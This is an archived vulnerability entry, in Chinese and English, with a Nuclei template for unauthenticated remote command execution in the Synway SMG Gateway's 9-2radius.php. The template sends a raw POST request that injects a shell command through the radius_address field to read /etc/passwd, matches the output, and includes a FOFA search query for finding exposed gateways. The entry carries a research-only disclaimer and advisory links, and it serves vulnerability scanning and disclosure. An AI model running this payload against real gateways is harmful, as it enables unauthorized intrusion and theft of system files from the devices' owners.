---
title: 'sanhuismg-radius-rce: Synway SMG Gateway 9-2radius.php - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Synway SMG Gateway
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/synway/synwaysmg-radius-rce.yaml
biupoc_url: https://poc.biu.life/ti/2-WfD-6tR5iWd_on4FSqCzGZ-tKh8eiZjI8zk5OHaTVYERvgjsS7ZqJLCep6qxd-bn0eEkw6JNNOubRxa2I_ywCUVesBeHJsuSxxTSMgTXj2mX0Rp1RTeTISlH-f4Q1WZjI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/synway/synwaysmg-radius-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-71284
- https://www.thehackerwire.com/synway-smg-gateway-rce-via-unauthenticated-os-command-injection/
- https://www.vulncheck.com/advisories/synway-smg-gateway-management-software-os-command-injection-via-radius-address
- https://github.com/advisories/GHSA-8mvw-jrmp-qqqj
- https://mrxn.net/jswz/synway-9-2radius-rce.html
- https://cve.imfht.com/poc_detail/2ad04c7ff1af7959bdecc3b4863d7c567159748d
- https://www.codeant.ai/vulnerability-database/cve-2025-71284
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-36128
- https://pentest-tools.com/vulnerabilities-exploits/synway-smg-gateway-9-2radiusphp-remote-command-execution_29087
---

# sanhuismg-radius-rce: Synway SMG Gateway 9-2radius.php - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2-WfD-6tR5iWd_on4FSqCzGZ-tKh8eiZjI8zk5OHaTVYERvgjsS7ZqJLCep6qxd-bn0eEkw6JNNOubRxa2I_ywCUVesBeHJsuSxxTSMgTXj2mX0Rp1RTeTISlH-f4Q1WZjI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Synway SMG Gateway
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Synway SMG Gateway Management Software contains a remote command execution vulnerability in 9-2radius.php, where the radius_address parameter is passed to a system() call without sanitization. This allows unauthenticated attackers to execute arbitrary commands on the server.

## PoC

```yaml
id: sanhuismg-radius-rce

info:
  name: Synway SMG Gateway 9-2radius.php - Remote Command Execution
  author: Chenkh
  severity: critical
  description: |
    Synway SMG Gateway Management Software contains a remote command execution vulnerability in 9-2radius.php, where the radius_address parameter is passed to a system() call without sanitization. This allows unauthenticated attackers to execute arbitrary commands on the server.
  reference:
    - https://mp.weixin.qq.com/s/PyepoFSuQ63E3RnpQa9nsA
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="text ml10 mr20" && (title="网关管理软件" || title="Gateway Management")
  tags: rce,synway,gateway,unauth

http:
  - raw:
      - |
        POST /en/9-2radius.php?authority=6 HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip
        Content-Type: application/x-www-form-urlencoded

        save=1&enable_radius=1&radius_address=/';cat /etc/passwd;+#

    matchers:
      - type: regex
        name: linux
        part: body
        regex:
          - 'root:.*:0:0:'
# digest: 4b0a00483046022100ade8aa1de0aff6141c205d64961f33cec938b8c747adf67edcdfa9f72f2b654d022100da890b47548ca45a91e2d49ed3c9a90290c28025afa7269d2c4205abef503875:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sanhuismg-radius-rce-synway-smg-gateway-9-2radius-php-remote-command-execution.yaml`](../../pocs/2026/2026_sanhuismg-radius-rce-synway-smg-gateway-9-2radius-php-remote-command-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/synway/synwaysmg-radius-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-71284
- https://www.thehackerwire.com/synway-smg-gateway-rce-via-unauthenticated-os-command-injection/
- https://www.vulncheck.com/advisories/synway-smg-gateway-management-software-os-command-injection-via-radius-address
- https://github.com/advisories/GHSA-8mvw-jrmp-qqqj
- https://mrxn.net/jswz/synway-9-2radius-rce.html
- https://cve.imfht.com/poc_detail/2ad04c7ff1af7959bdecc3b4863d7c567159748d
- https://www.codeant.ai/vulnerability-database/cve-2025-71284
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-36128
- https://pentest-tools.com/vulnerabilities-exploits/synway-smg-gateway-9-2radiusphp-remote-command-execution_29087
